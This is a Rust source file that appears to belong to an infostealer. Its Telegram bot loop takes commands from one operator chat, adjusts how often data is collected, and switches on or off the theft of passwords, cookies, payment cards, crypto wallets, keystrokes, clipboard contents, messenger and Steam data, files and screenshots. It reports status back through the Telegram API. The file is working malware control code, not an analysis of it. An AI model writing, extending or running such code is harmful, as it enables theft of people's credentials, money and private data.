use crate::config::{self, Config};
use std::time::Duration;

pub fn poll_loop(cfg: Config) -> anyhow::Result<()> {
    let mut offset = 0i64;
    loop {
        let url = format!(
            "https://api.telegram.org/bot{}/getUpdates?timeout=30&offset={}",
            cfg.bot_token, offset
        );
        let resp: serde_json::Value = match reqwest::blocking::get(&url) {
            Ok(r) => r.json().unwrap_or_default(),
            Err(_) => { std::thread::sleep(Duration::from_secs(5)); continue; }
        };
        if let Some(updates) = resp["result"].as_array() {
            for u in updates {
                if let Some(id) = u["update_id"].as_i64() {
                    offset = id + 1;
                }
                if let Some(msg) = u["message"].as_object() {
                    let text = msg["text"].as_str().unwrap_or("");
                    let chat = msg["chat"]["id"].as_i64().unwrap_or(0);
                    if chat != cfg.chat_id { continue; }
                    handle_command(&cfg, text);
                }
            }
        }
        std::thread::sleep(Duration::from_secs(1));
    }
}

fn handle_command(cfg: &Config, text: &str) {
    let parts: Vec<&str> = text.split_whitespace().collect();
    if parts.is_empty() { return; }
    let path = config::config_path();
    let mut cur = config::load(&path).unwrap_or(cfg.clone());
    match parts[0] {
        "/interval" => {
            if let Ok(n) = parts.get(1).unwrap_or(&"30").parse::<u64>() {
                cur.interval_min = n;
                let _ = config::save(&path, &cur);
                reply(cfg, &format!("interval={n}min"));
            }
        }
        "/toggle" => {
            if let Some(what) = parts.get(1) {
                let v = cur.collect.clone();
                // грубо: переключаем все поля по имени
                let mut new = v.clone();
                match *what {
                    "passwords" => new.passwords = !v.passwords,
                    "cookies" => new.cookies = !v.cookies,
                    "autofill" => new.autofill = !v.autofill,
                    "history" => new.history = !v.history,
                    "cards" => new.cards = !v.cards,
                    "wallets" => new.wallets = !v.wallets,
                    "clip" => new.clip = !v.clip,
                    "keylog" => new.keylog = !v.keylog,
                    "messengers" => new.messengers = !v.messengers,
                    "steam" => new.steam = !v.steam,
                    "files" => new.files = !v.files,
                    "screenshot" => new.screenshot = !v.screenshot,
                    _ => { reply(cfg, "unknown toggle"); return; }
                }
                cur.collect = new;
                let _ = config::save(&path, &cur);
                reply(cfg, &format!("toggled {what}"));
            }
        }
        "/status" => {
            reply(cfg, &format!("{cur:?}"));
        }
        _ => {}
    }
}

fn reply(cfg: &Config, text: &str) {
    let url = format!("https://api.telegram.org/bot{}/sendMessage", cfg.bot_token);
    let _ = reqwest::blocking::Client::new()
        .post(&url)
        .form(&[("chat_id", cfg.chat_id.to_string()), ("text", text.to_string())])
        .send();
}
